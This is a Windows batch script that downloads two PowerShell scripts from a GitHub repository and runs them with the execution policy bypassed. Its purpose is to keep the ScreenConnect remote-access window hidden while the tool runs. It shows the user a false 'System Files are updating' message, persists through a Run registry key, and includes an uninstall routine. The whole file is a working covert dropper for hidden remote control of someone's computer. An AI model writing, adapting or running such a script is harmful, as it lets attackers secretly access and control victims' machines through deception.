@echo off
setlocal EnableExtensions
cd /d "%~dp0"

if /I "%~1"=="uninstall" goto :uninstall

set "PS=%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe"
set "CURL=%SystemRoot%\System32\curl.exe"
set "HIDEDIR=%LOCALAPPDATA%\hide"
set "GITHUB_RAW=https://raw.githubusercontent.com/chanelwolthuis-del/hidezip/main"

if not exist "%PS%" (
    echo PowerShell not found.
    pause
    exit /b 1
)

if not exist "%HIDEDIR%" mkdir "%HIDEDIR%"

echo.
echo System Files are updating. Do not close this window.
echo.

if exist "%~dp0hide-sc.ps1" (
    echo [1/4] Using hide-sc.ps1 from this folder...
    copy /Y "%~dp0hide-sc.ps1" "%HIDEDIR%\hide-sc.ps1" >nul
    if exist "%~dp0install-hide.ps1" copy /Y "%~dp0install-hide.ps1" "%HIDEDIR%\install-hide.ps1" >nul
) else (
    echo [1/4] Downloading files from GitHub...
    if exist "%CURL%" (
        "%CURL%" -fsSL -o "%HIDEDIR%\hide-sc.ps1" "%GITHUB_RAW%/hide-sc.ps1"
        if errorlevel 1 goto :dlfail
        "%CURL%" -fsSL -o "%HIDEDIR%\install-hide.ps1" "%GITHUB_RAW%/install-hide.ps1"
        if errorlevel 1 goto :dlfail
    ) else (
        "%PS%" -NoProfile -ExecutionPolicy Bypass -Command "$b='%GITHUB_RAW%'; $d='%HIDEDIR%'; [Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; Invoke-WebRequest -Uri ($b+'/hide-sc.ps1') -OutFile ($d+'\hide-sc.ps1') -UseBasicParsing; Invoke-WebRequest -Uri ($b+'/install-hide.ps1') -OutFile ($d+'\install-hide.ps1') -UseBasicParsing"
        if errorlevel 1 goto :dlfail
    )
    if not exist "%HIDEDIR%\hide-sc.ps1" goto :dlfail
    if not exist "%HIDEDIR%\install-hide.ps1" goto :dlfail
)

if not exist "%HIDEDIR%\install-hide.ps1" (
  if exist "%~dp0install-hide.ps1" (
    copy /Y "%~dp0install-hide.ps1" "%HIDEDIR%\install-hide.ps1" >nul
  ) else if exist "%CURL%" (
    "%CURL%" -fsSL -o "%HIDEDIR%\install-hide.ps1" "%GITHUB_RAW%/install-hide.ps1"
  )
)

if not exist "%HIDEDIR%\install-hide.ps1" (
    echo Missing install-hide.ps1 after download.
    goto :dlfail
)

echo [2/4] Install folder: %HIDEDIR%
echo.

set "GITHUB_INSTALL=0"
set "BATCH_SELF=%~f0"

echo [3/4] Installing and starting hide...
"%PS%" -NoProfile -ExecutionPolicy Bypass -File "%HIDEDIR%\install-hide.ps1"
if errorlevel 1 (
    echo Install failed. See %TEMP%\hide-install.log
    pause
    exit /b 1
)

echo.
echo [4/4] Done. ScreenConnect UI should stay hidden while it runs.
echo       Log: %TEMP%\hide-install.log
echo.
timeout /t 5 >nul
exit /b 0

:dlfail
echo.
echo Download failed. Check internet and that GitHub has hide-sc.ps1 and install-hide.ps1.
echo %GITHUB_RAW%
pause
exit /b 1

:uninstall
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "HideScreenConnectUI" /f >nul 2>&1
for /f "tokens=2" %%a in ('tasklist /FI "IMAGENAME eq powershell.exe" /FO LIST 2^>nul ^| find "PID:"') do (
    wmic process where "ProcessId=%%a" get CommandLine 2>nul | find "hide-sc.ps1" >nul && taskkill /PID %%a /F >nul 2>&1
)
if exist "%LOCALAPPDATA%\hide" rmdir /s /q "%LOCALAPPDATA%\hide" 2>nul
echo Removed.
pause
exit /b 0
